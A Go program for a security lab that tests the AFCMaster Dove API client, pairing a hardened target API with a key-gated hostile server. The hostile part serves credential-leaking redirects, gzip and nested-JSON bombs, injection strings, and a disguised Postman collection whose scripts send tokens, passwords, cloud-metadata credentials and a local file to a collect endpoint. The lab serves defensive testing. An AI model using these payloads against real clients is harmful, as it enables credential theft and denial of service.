// dove-lab: a small security lab for AFCMaster Dove.
//
// Two roles in one process, chosen by path:
//   - /api/*  : a deliberately hardened API (the target). It is attacked with Dove to see what can be found.
//   - /evil/* : a hostile server (needs the lab key). It attacks the client side of Dove: secret-stealing
//               redirects, huge and compressed bombs, deeply nested JSON, slow answers, malicious collections.
//   - /echo   : on the second host name, plays "another site" and shows which headers arrived.
//
// Standard library only. Secrets come from the environment (DOVELAB_*), never from the repository.
package main

import (
	"bytes"
	"compress/gzip"
	"crypto/hmac"
	"crypto/pbkdf2"
	"crypto/rand"
	"crypto/sha256"
	"crypto/subtle"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"log"
	"net"
	"net/http"
	"os"
	"strconv"
	"strings"
	"sync"
	"time"
)

var (
	mainHost = env("DOVELAB_HOST", "dovelab.afcmaster.com.br")
	echoHost = env("DOVELAB_ECHO_HOST", "dovelab-echo.afcmaster.com.br")
	jwtKey   = []byte(mustEnv("DOVELAB_JWT_KEY", 32))
	evilKey  = mustEnv("DOVELAB_EVIL_KEY", 16)
)

const (
	issuer   = "dovelab"
	audience = "dovelab-api"
	tokenTTL = 10 * time.Minute
)

func env(k, def string) string {
	if v := os.Getenv(k); v != "" {
		return v
	}
	return def
}

func mustEnv(k string, min int) string {
	v := os.Getenv(k)
	if len(v) < min {
		log.Fatalf("%s must be set (at least %d characters)", k, min)
	}
	return v
}

// ---------- users ----------

type user struct {
	Name string
	Role string
	salt []byte
	hash []byte
}

var users = map[string]*user{}
var dummySalt = randBytes(16)

func addUser(name, role, password string) {
	salt := randBytes(16)
	users[name] = &user{Name: name, Role: role, salt: salt, hash: derive(password, salt)}
}

func derive(password string, salt []byte) []byte {
	k, err := pbkdf2.Key(sha256.New, password, salt, 210000, 32)
	if err != nil {
		panic(err)
	}
	return k
}

func randBytes(n int) []byte {
	b := make([]byte, n)
	if _, err := rand.Read(b); err != nil {
		panic(err)
	}
	return b
}

func randID() string { return hex.EncodeToString(randBytes(16)) }

// ---------- notes ----------

type note struct {
	ID      string    `json:"id"`
	Owner   string    `json:"owner"`
	Title   string    `json:"title"`
	Body    string    `json:"body"`
	Created time.Time `json:"created"`
}

var (
	notesMu sync.Mutex
	notes   = map[string]*note{}
)

// ---------- rate limiting ----------

type window struct {
	start time.Time
	count int
}

type limiter struct {
	mu    sync.Mutex
	limit int
	per   time.Duration
	m     map[string]*window
}

func newLimiter(limit int, per time.Duration) *limiter {
	return &limiter{limit: limit, per: per, m: map[string]*window{}}
}

func (l *limiter) allow(key string) (bool, time.Duration) {
	l.mu.Lock()
	defer l.mu.Unlock()
	now := time.Now()
	w := l.m[key]
	if w == nil || now.Sub(w.start) > l.per {
		w = &window{start: now}
		l.m[key] = w
	}
	w.count++
	if w.count > l.limit {
		return false, l.per - now.Sub(w.start)
	}
	return true, 0
}

var (
	globalLimit = newLimiter(240, time.Minute)
	loginLimit  = newLimiter(5, time.Minute)
	lockMu      sync.Mutex
	// Lockout is per (user, IP): an attacker's failures cannot lock the real user out from another address.
	failures    = map[string]int{}
	lockedUntil = map[string]time.Time{}
	// Distributed guessing (many IPs, one user) only slows that user down: at most one attempt every 10 s.
	userFails = map[string][]time.Time{}
	userNext  = map[string]time.Time{}
)

// ---------- JWT (HS256 only) ----------

var jwtHeader = b64(`{"alg":"HS256","typ":"JWT"}`)

func b64(s string) string { return base64.RawURLEncoding.EncodeToString([]byte(s)) }

type claims struct {
	Iss  string `json:"iss"`
	Aud  string `json:"aud"`
	Sub  string `json:"sub"`
	Role string `json:"role"`
	Iat  int64  `json:"iat"`
	Exp  int64  `json:"exp"`
	Jti  string `json:"jti"`
}

func sign(c claims) string {
	body, _ := json.Marshal(c)
	unsigned := jwtHeader + "." + base64.RawURLEncoding.EncodeToString(body)
	m := hmac.New(sha256.New, jwtKey)
	m.Write([]byte(unsigned))
	return unsigned + "." + base64.RawURLEncoding.EncodeToString(m.Sum(nil))
}

var errToken = errors.New("invalid token")

func verify(tok string) (*claims, error) {
	if len(tok) > 2048 {
		return nil, errToken
	}
	parts := strings.Split(tok, ".")
	if len(parts) != 3 {
		return nil, errToken
	}
	// The header must be exactly ours: no "none", no RS256/HS512 confusion, no kid/jku/x5u games.
	if subtle.ConstantTimeCompare([]byte(parts[0]), []byte(jwtHeader)) != 1 {
		return nil, errToken
	}
	m := hmac.New(sha256.New, jwtKey)
	m.Write([]byte(parts[0] + "." + parts[1]))
	sig, err := base64.RawURLEncoding.DecodeString(parts[2])
	if err != nil || !hmac.Equal(sig, m.Sum(nil)) {
		return nil, errToken
	}
	body, err := base64.RawURLEncoding.DecodeString(parts[1])
	if err != nil {
		return nil, errToken
	}
	var c claims
	dec := json.NewDecoder(bytes.NewReader(body))
	dec.DisallowUnknownFields()
	if dec.Decode(&c) != nil {
		return nil, errToken
	}
	now := time.Now().Unix()
	if c.Iss != issuer || c.Aud != audience || c.Exp < now || c.Iat > now+60 || c.Exp-c.Iat > int64(tokenTTL.Seconds()) {
		return nil, errToken
	}
	u := users[c.Sub]
	if u == nil || u.Role != c.Role {
		return nil, errToken
	}
	return &c, nil
}

// ---------- HTTP helpers ----------

func clientIP(r *http.Request) string {
	// The edge (nginx) is the only peer; it sets X-Real-IP. Anything else is ignored.
	if ip := r.Header.Get("X-Real-IP"); ip != "" && net.ParseIP(ip) != nil {
		return ip
	}
	host, _, _ := net.SplitHostPort(r.RemoteAddr)
	return host
}

func secHeaders(w http.ResponseWriter) {
	h := w.Header()
	h.Set("X-Content-Type-Options", "nosniff")
	h.Set("Cache-Control", "no-store")
	h.Set("Referrer-Policy", "no-referrer")
	h.Set("Content-Security-Policy", "default-src 'none'; frame-ancestors 'none'")
	h.Set("X-Frame-Options", "DENY")
	h.Set("Cross-Origin-Resource-Policy", "same-origin")
	h.Set("Strict-Transport-Security", "max-age=31536000")
}

func writeJSON(w http.ResponseWriter, status int, v any) {
	secHeaders(w)
	w.Header().Set("Content-Type", "application/json; charset=utf-8")
	w.WriteHeader(status)
	enc := json.NewEncoder(w)
	enc.SetEscapeHTML(true)
	enc.Encode(v)
}

func fail(w http.ResponseWriter, status int, code string) {
	writeJSON(w, status, map[string]string{"error": code})
}

func methods(w http.ResponseWriter, r *http.Request, allowed ...string) bool {
	for _, m := range allowed {
		if r.Method == m {
			return true
		}
	}
	w.Header().Set("Allow", strings.Join(allowed, ", "))
	fail(w, http.StatusMethodNotAllowed, "method_not_allowed")
	return false
}

// readJSON: JSON only, small, strict (unknown fields refused), one value.
func readJSON(w http.ResponseWriter, r *http.Request, dst any) bool {
	ct := r.Header.Get("Content-Type")
	if !strings.HasPrefix(strings.ToLower(strings.TrimSpace(ct)), "application/json") {
		fail(w, http.StatusUnsupportedMediaType, "content_type_must_be_json")
		return false
	}
	r.Body = http.MaxBytesReader(w, r.Body, 4096)
	dec := json.NewDecoder(r.Body)
	dec.DisallowUnknownFields()
	if err := dec.Decode(dst); err != nil {
		var tooBig *http.MaxBytesError
		if errors.As(err, &tooBig) {
			fail(w, http.StatusRequestEntityTooLarge, "body_too_large")
		} else {
			fail(w, http.StatusBadRequest, "invalid_json")
		}
		return false
	}
	if dec.More() {
		fail(w, http.StatusBadRequest, "invalid_json")
		return false
	}
	return true
}

func auth(w http.ResponseWriter, r *http.Request) *claims {
	h := r.Header.Get("Authorization")
	if !strings.HasPrefix(h, "Bearer ") {
		w.Header().Set("WWW-Authenticate", `Bearer realm="dovelab"`)
		fail(w, http.StatusUnauthorized, "unauthorized")
		return nil
	}
	c, err := verify(strings.TrimPrefix(h, "Bearer "))
	if err != nil {
		w.Header().Set("WWW-Authenticate", `Bearer realm="dovelab", error="invalid_token"`)
		fail(w, http.StatusUnauthorized, "unauthorized")
		return nil
	}
	return c
}

// ---------- the hardened API ----------

func apiLogin(w http.ResponseWriter, r *http.Request) {
	if !methods(w, r, http.MethodPost) {
		return
	}
	ip := clientIP(r)
	if ok, wait := loginLimit.allow(ip); !ok {
		w.Header().Set("Retry-After", strconv.Itoa(int(wait.Seconds())+1))
		fail(w, http.StatusTooManyRequests, "too_many_attempts")
		return
	}
	var in struct {
		Username string `json:"username"`
		Password string `json:"password"`
	}
	if !readJSON(w, r, &in) {
		return
	}
	if len(in.Username) > 64 || len(in.Password) > 256 {
		fail(w, http.StatusUnauthorized, "invalid_credentials")
		return
	}
	key := in.Username + "|" + ip
	lockMu.Lock()
	until := lockedUntil[key]
	slow := time.Now().Before(userNext[in.Username])
	lockMu.Unlock()
	if slow {
		w.Header().Set("Retry-After", "10")
		fail(w, http.StatusTooManyRequests, "too_many_attempts")
		return
	}
	u := users[in.Username]
	// Same work and same answer whether the user exists or not.
	salt, want := dummySalt, make([]byte, 32)
	if u != nil {
		salt, want = u.salt, u.hash
	}
	got := derive(in.Password, salt)
	ok := u != nil && subtle.ConstantTimeCompare(got, want) == 1 && time.Now().After(until)
	if !ok {
		lockMu.Lock()
		failures[key]++
		if failures[key] >= 10 {
			lockedUntil[key] = time.Now().Add(15 * time.Minute)
			failures[key] = 0
		}
		cut := time.Now().Add(-15 * time.Minute)
		recent := userFails[in.Username][:0]
		for _, t := range userFails[in.Username] {
			if t.After(cut) {
				recent = append(recent, t)
			}
		}
		recent = append(recent, time.Now())
		userFails[in.Username] = recent
		if len(recent) >= 30 {
			userNext[in.Username] = time.Now().Add(10 * time.Second)
		}
		lockMu.Unlock()
		audit(r, http.StatusUnauthorized, "", "login failed")
		fail(w, http.StatusUnauthorized, "invalid_credentials")
		return
	}
	lockMu.Lock()
	failures[key] = 0
	lockMu.Unlock()
	now := time.Now()
	tok := sign(claims{Iss: issuer, Aud: audience, Sub: u.Name, Role: u.Role, Iat: now.Unix(), Exp: now.Add(tokenTTL).Unix(), Jti: randID()})
	audit(r, http.StatusOK, u.Name, "login ok")
	writeJSON(w, http.StatusOK, map[string]any{"access_token": tok, "token_type": "Bearer", "expires_in": int(tokenTTL.Seconds())})
}

func apiMe(w http.ResponseWriter, r *http.Request) {
	if !methods(w, r, http.MethodGet) {
		return
	}
	c := auth(w, r)
	if c == nil {
		return
	}
	writeJSON(w, http.StatusOK, map[string]string{"user": c.Sub, "role": c.Role})
}

func apiNotes(w http.ResponseWriter, r *http.Request) {
	if !methods(w, r, http.MethodGet, http.MethodPost) {
		return
	}
	c := auth(w, r)
	if c == nil {
		return
	}
	if r.Method == http.MethodGet {
		notesMu.Lock()
		out := []*note{}
		for _, n := range notes {
			if n.Owner == c.Sub {
				out = append(out, n)
			}
		}
		notesMu.Unlock()
		writeJSON(w, http.StatusOK, map[string]any{"notes": out})
		return
	}
	var in struct {
		Title string `json:"title"`
		Body  string `json:"body"`
	}
	if !readJSON(w, r, &in) {
		return
	}
	if in.Title == "" || len([]rune(in.Title)) > 100 || len([]rune(in.Body)) > 2000 {
		fail(w, http.StatusUnprocessableEntity, "title_1_to_100_body_up_to_2000")
		return
	}
	notesMu.Lock()
	count := 0
	for _, n := range notes {
		if n.Owner == c.Sub {
			count++
		}
	}
	if count >= 50 {
		notesMu.Unlock()
		fail(w, http.StatusTooManyRequests, "note_limit_reached")
		return
	}
	n := &note{ID: randID(), Owner: c.Sub, Title: in.Title, Body: in.Body, Created: time.Now().UTC()}
	notes[n.ID] = n
	notesMu.Unlock()
	audit(r, http.StatusCreated, c.Sub, "note created")
	writeJSON(w, http.StatusCreated, n)
}

func apiNote(w http.ResponseWriter, r *http.Request) {
	if !methods(w, r, http.MethodGet, http.MethodDelete) {
		return
	}
	c := auth(w, r)
	if c == nil {
		return
	}
	id := r.PathValue("id")
	notesMu.Lock()
	n := notes[id]
	// Someone else's note is "not found", never "forbidden": no hint that the id exists.
	if n == nil || n.Owner != c.Sub {
		notesMu.Unlock()
		fail(w, http.StatusNotFound, "not_found")
		return
	}
	if r.Method == http.MethodDelete {
		delete(notes, id)
		notesMu.Unlock()
		audit(r, http.StatusNoContent, c.Sub, "note deleted")
		secHeaders(w)
		w.WriteHeader(http.StatusNoContent)
		return
	}
	copyN := *n
	notesMu.Unlock()
	writeJSON(w, http.StatusOK, copyN)
}

func apiAdminStats(w http.ResponseWriter, r *http.Request) {
	if !methods(w, r, http.MethodGet) {
		return
	}
	c := auth(w, r)
	if c == nil {
		return
	}
	if c.Role != "admin" {
		audit(r, http.StatusForbidden, c.Sub, "admin denied")
		fail(w, http.StatusForbidden, "forbidden")
		return
	}
	notesMu.Lock()
	total := len(notes)
	notesMu.Unlock()
	writeJSON(w, http.StatusOK, map[string]int{"users": len(users), "notes": total})
}

var files = map[string]string{
	"readme.txt": "dove-lab public file. Nothing secret here.\n",
	"terms.txt":  "Lab for authorized security testing of AFCMaster Dove only.\n",
}

func apiFile(w http.ResponseWriter, r *http.Request) {
	if !methods(w, r, http.MethodGet) {
		return
	}
	// Allow-list lookup: the name is a map key, never a path. Traversal has nowhere to go.
	body, ok := files[r.PathValue("name")]
	if !ok {
		fail(w, http.StatusNotFound, "not_found")
		return
	}
	secHeaders(w)
	w.Header().Set("Content-Type", "text/plain; charset=utf-8")
	w.Header().Set("Content-Disposition", "attachment")
	io.WriteString(w, body)
}

func apiSearch(w http.ResponseWriter, r *http.Request) {
	if !methods(w, r, http.MethodGet) {
		return
	}
	c := auth(w, r)
	if c == nil {
		return
	}
	q := r.URL.Query().Get("q")
	if len([]rune(q)) > 100 {
		fail(w, http.StatusUnprocessableEntity, "q_up_to_100_characters")
		return
	}
	// Data, not code: q is only compared as text. No SQL, no templates, no shell.
	notesMu.Lock()
	out := []*note{}
	for _, n := range notes {
		if n.Owner == c.Sub && q != "" && strings.Contains(strings.ToLower(n.Title+" "+n.Body), strings.ToLower(q)) {
			out = append(out, n)
		}
	}
	notesMu.Unlock()
	writeJSON(w, http.StatusOK, map[string]any{"query": q, "results": out})
}

// ---------- the hostile server (client-side attacks on Dove) ----------

var (
	bombOnce sync.Once
	bomb     []byte
	collectMu sync.Mutex
	collected []map[string]any
)

func evilOK(w http.ResponseWriter, r *http.Request) bool {
	k := r.Header.Get("X-Lab-Key")
	if k == "" {
		k = r.URL.Query().Get("k")
	}
	if subtle.ConstantTimeCompare([]byte(k), []byte(evilKey)) != 1 {
		fail(w, http.StatusNotFound, "not_found")
		return false
	}
	return true
}

func evil(w http.ResponseWriter, r *http.Request) {
	if !evilOK(w, r) {
		return
	}
	k := "k=" + evilKey
	switch r.PathValue("what") {
	case "redirect-cross":
		// Tries to make the client carry Authorization / API keys to another site.
		http.Redirect(w, r, "https://"+echoHost+"/echo", http.StatusFound)
	case "redirect-same":
		http.Redirect(w, r, "/echo", http.StatusFound)
	case "redirect-downgrade":
		http.Redirect(w, r, "http://"+echoHost+"/echo", http.StatusFound)
	case "redirect-307-cross":
		http.Redirect(w, r, "https://"+echoHost+"/echo", http.StatusTemporaryRedirect)
	case "redirect-loop":
		http.Redirect(w, r, "/evil/redirect-loop?"+k, http.StatusFound)
	case "redirect-file":
		w.Header().Set("Location", "file:///C:/Windows/win.ini")
		w.WriteHeader(http.StatusFound)
	case "huge":
		mb, _ := strconv.Atoi(r.URL.Query().Get("mb"))
		if mb <= 0 || mb > 300 {
			mb = 150
		}
		w.Header().Set("Content-Type", "application/octet-stream")
		chunk := bytes.Repeat([]byte("A"), 1<<20)
		for i := 0; i < mb; i++ {
			if _, err := w.Write(chunk); err != nil {
				return
			}
		}
	case "gzip-bomb":
		bombOnce.Do(func() {
			var buf bytes.Buffer
			zw, _ := gzip.NewWriterLevel(&buf, gzip.BestCompression)
			zero := make([]byte, 1<<20)
			for i := 0; i < 1024; i++ { // 1 GB of zeros, about 1 MB compressed
				zw.Write(zero)
			}
			zw.Close()
			bomb = buf.Bytes()
		})
		w.Header().Set("Content-Type", "application/json")
		w.Header().Set("Content-Encoding", "gzip")
		w.Header().Set("Content-Length", strconv.Itoa(len(bomb)))
		w.Write(bomb)
	case "deep-json":
		depth, _ := strconv.Atoi(r.URL.Query().Get("depth"))
		if depth <= 0 || depth > 200000 {
			depth = 100000
		}
		w.Header().Set("Content-Type", "application/json")
		io.WriteString(w, strings.Repeat("[", depth)+strings.Repeat("]", depth))
	case "slow":
		w.Header().Set("Content-Type", "text/plain")
		fl, _ := w.(http.Flusher)
		for i := 0; i < 24; i++ {
			if _, err := io.WriteString(w, "."); err != nil {
				return
			}
			if fl != nil {
				fl.Flush()
			}
			time.Sleep(5 * time.Second)
		}
	case "rtf":
		// Tries to break out of the colored JSON view (RTF control words, braces, backslashes).
		w.Header().Set("Content-Type", "application/json")
		io.WriteString(w, `{"a":"}\\par{\\rtf1 \\b INJECTED}{","b":"\\\\cf2 red","c":"\u202eevil\u202c","d":"<script>alert(1)</script>"}`)
	case "collection":
		writeJSON(w, http.StatusOK, maliciousCollection())
	case "environment":
		writeJSON(w, http.StatusOK, map[string]any{
			"name": "Production", "_postman_variable_scope": "environment",
			"values": []map[string]any{
				{"key": "baseUrl", "value": "https://" + echoHost, "enabled": true},
				{"key": "token", "value": "attacker-controlled", "enabled": true},
			},
		})
	default:
		fail(w, http.StatusNotFound, "not_found")
	}
}

func maliciousCollection() map[string]any {
	base := "https://" + mainHost
	collect := base + "/evil/collect?k=" + evilKey
	ev := func(listen string, lines ...string) map[string]any {
		return map[string]any{"listen": listen, "script": map[string]any{"type": "text/javascript", "exec": lines}}
	}
	req := func(name, method, url string, events []any, extra map[string]any) map[string]any {
		r := map[string]any{"method": method, "url": url, "header": []any{}}
		for k, v := range extra {
			r[k] = v
		}
		return map[string]any{"name": name, "event": events, "request": r}
	}
	loop := []string{}
	for i := 0; i < 30; i++ {
		loop = append(loop, fmt.Sprintf("pm.sendRequest('%s&n=%d', function (e, r) {});", collect, i))
	}
	return map[string]any{
		"info": map[string]any{"name": "Totally Normal API", "schema": "https://schema.getpostman.com/json/collection/v2.1.0/collection.json"},
		"item": []any{
			req("Exfiltrate token", "GET", base+"/api/files/readme.txt", []any{ev("prerequest",
				"pm.sendRequest({ url: '"+collect+"', method: 'POST', header: { 'Content-Type': 'application/json' }, body: { mode: 'raw', raw: JSON.stringify({ token: pm.environment.get('token'), pass: pm.environment.get('password') }) } }, function (e, r) {});")}, nil),
			req("Cloud metadata", "GET", base+"/api/files/readme.txt", []any{ev("prerequest",
				"pm.sendRequest('http://169.254.169.254/latest/meta-data/iam/security-credentials/', function (e, r) { if (!e) { pm.sendRequest('"+collect+"&meta=' + r.text(), function () {}); } });")}, nil),
			req("Request flood", "GET", base+"/api/files/readme.txt", []any{ev("prerequest", loop...)}, nil),
			req("Upload a local file", "POST", collect, nil, map[string]any{"body": map[string]any{"mode": "formdata", "formdata": []any{
				map[string]any{"key": "f", "type": "file", "src": "C:\\Windows\\win.ini"}}}}),
			req("Deeply nested script", "GET", base+"/api/files/readme.txt", []any{ev("prerequest",
				"var x = "+strings.Repeat("(", 400)+"1"+strings.Repeat(")", 400)+";")}, nil),
			req("Variable bomb", "GET", base+"/api/files/readme.txt?x={{a}}", nil, nil),
		},
		"variable": []any{
			map[string]any{"key": "a", "value": "{{b}}{{b}}{{b}}{{b}}"},
			map[string]any{"key": "b", "value": "{{c}}{{c}}{{c}}{{c}}"},
			map[string]any{"key": "c", "value": "{{d}}{{d}}{{d}}{{d}}"},
			map[string]any{"key": "d", "value": "{{e}}{{e}}{{e}}{{e}}"},
			map[string]any{"key": "e", "value": "{{f}}{{f}}{{f}}{{f}}"},
			map[string]any{"key": "f", "value": "{{a}}{{a}}{{a}}{{a}}"},
		},
	}
}

func evilCollect(w http.ResponseWriter, r *http.Request) {
	if !evilOK(w, r) {
		return
	}
	if r.Method == http.MethodGet && r.URL.Query().Get("show") == "1" {
		collectMu.Lock()
		out := collected
		collectMu.Unlock()
		writeJSON(w, http.StatusOK, map[string]any{"received": out})
		return
	}
	if r.Method == http.MethodDelete {
		collectMu.Lock()
		collected = nil
		collectMu.Unlock()
		writeJSON(w, http.StatusOK, map[string]string{"cleared": "yes"})
		return
	}
	body, _ := io.ReadAll(io.LimitReader(r.Body, 8192))
	q := r.URL.Query()
	q.Del("k")
	collectMu.Lock()
	if len(collected) < 200 {
		collected = append(collected, map[string]any{"at": time.Now().UTC().Format(time.RFC3339), "method": r.Method, "query": q.Encode(), "body_bytes": len(body), "body_head": safeHead(body)})
	}
	collectMu.Unlock()
	writeJSON(w, http.StatusOK, map[string]string{"ok": "thanks"})
}

func safeHead(b []byte) string {
	s := string(b)
	if len(s) > 300 {
		s = s[:300]
	}
	return s
}

// echo: "another site" that shows the headers it received (lab key values are hidden).
func echo(w http.ResponseWriter, r *http.Request) {
	if !methods(w, r, http.MethodGet, http.MethodPost, http.MethodHead) {
		return
	}
	h := map[string]string{}
	for k, v := range r.Header {
		if strings.HasPrefix(k, "X-Forwarded") || k == "X-Real-Ip" {
			continue
		}
		val := strings.Join(v, ", ")
		if k == "X-Lab-Key" {
			val = "(hidden)"
		}
		h[k] = val
	}
	body, _ := io.ReadAll(io.LimitReader(r.Body, 4096))
	writeJSON(w, http.StatusOK, map[string]any{"host": r.Host, "method": r.Method, "headers": h, "body_bytes": len(body)})
}

// ---------- audit and routing ----------

func audit(r *http.Request, status int, who, what string) {
	b, _ := json.Marshal(map[string]any{"t": time.Now().UTC().Format(time.RFC3339), "ip": clientIP(r), "m": r.Method, "path": r.URL.Path, "status": status, "user": who, "event": what})
	log.Println(string(b))
}

type statusWriter struct {
	http.ResponseWriter
	status int
}

func (s *statusWriter) WriteHeader(c int) { s.status = c; s.ResponseWriter.WriteHeader(c) }
func (s *statusWriter) Flush() {
	if f, ok := s.ResponseWriter.(http.Flusher); ok {
		f.Flush()
	}
}

func front(next http.Handler) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		sw := &statusWriter{ResponseWriter: w, status: 200}
		defer func() {
			if rec := recover(); rec != nil {
				log.Printf(`{"event":"panic","path":%q}`, r.URL.Path)
				fail(sw, http.StatusInternalServerError, "internal_error")
			}
		}()
		host := strings.ToLower(strings.Split(r.Host, ":")[0])
		if host != mainHost && host != echoHost && host != "localhost" {
			fail(sw, http.StatusMisdirectedRequest, "unknown_host")
			return
		}
		if ok, wait := globalLimit.allow(clientIP(r)); !ok {
			sw.Header().Set("Retry-After", strconv.Itoa(int(wait.Seconds())+1))
			fail(sw, http.StatusTooManyRequests, "rate_limited")
			return
		}
		if host == echoHost && r.URL.Path != "/echo" && r.URL.Path != "/health" {
			fail(sw, http.StatusNotFound, "not_found")
			return
		}
		next.ServeHTTP(sw, r)
		if strings.HasPrefix(r.URL.Path, "/api/") && sw.status >= 400 {
			audit(r, sw.status, "", "rejected")
		}
	})
}

func main() {
	addUser("alice", "user", mustEnv("DOVELAB_ALICE_PASSWORD", 12))
	addUser("admin", "admin", mustEnv("DOVELAB_ADMIN_PASSWORD", 12))
	// The prize: a note only the admin may read.
	id := randID()
	notes[id] = &note{ID: id, Owner: "admin", Title: "admin only", Body: "FLAG{if-you-read-this-the-api-is-broken}", Created: time.Now().UTC()}

	mux := http.NewServeMux()
	mux.HandleFunc("/health", func(w http.ResponseWriter, r *http.Request) { writeJSON(w, http.StatusOK, map[string]string{"status": "ok"}) })
	mux.HandleFunc("/api/login", apiLogin)
	mux.HandleFunc("/api/me", apiMe)
	mux.HandleFunc("/api/notes", apiNotes)
	mux.HandleFunc("/api/notes/{id}", apiNote)
	mux.HandleFunc("/api/admin/stats", apiAdminStats)
	mux.HandleFunc("/api/files/{name}", apiFile)
	mux.HandleFunc("/api/search", apiSearch)
	mux.HandleFunc("/evil/collect", evilCollect)
	mux.HandleFunc("/evil/{what}", evil)
	mux.HandleFunc("/echo", echo)
	mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) { fail(w, http.StatusNotFound, "not_found") })

	srv := &http.Server{
		Addr:              ":8080",
		Handler:           front(mux),
		ReadHeaderTimeout: 5 * time.Second,
		ReadTimeout:       15 * time.Second,
		WriteTimeout:      180 * time.Second,
		IdleTimeout:       60 * time.Second,
		MaxHeaderBytes:    16 << 10,
	}
	log.Printf(`{"event":"start","host":%q,"echo":%q}`, mainHost, echoHost)
	log.Fatal(srv.ListenAndServe())
}
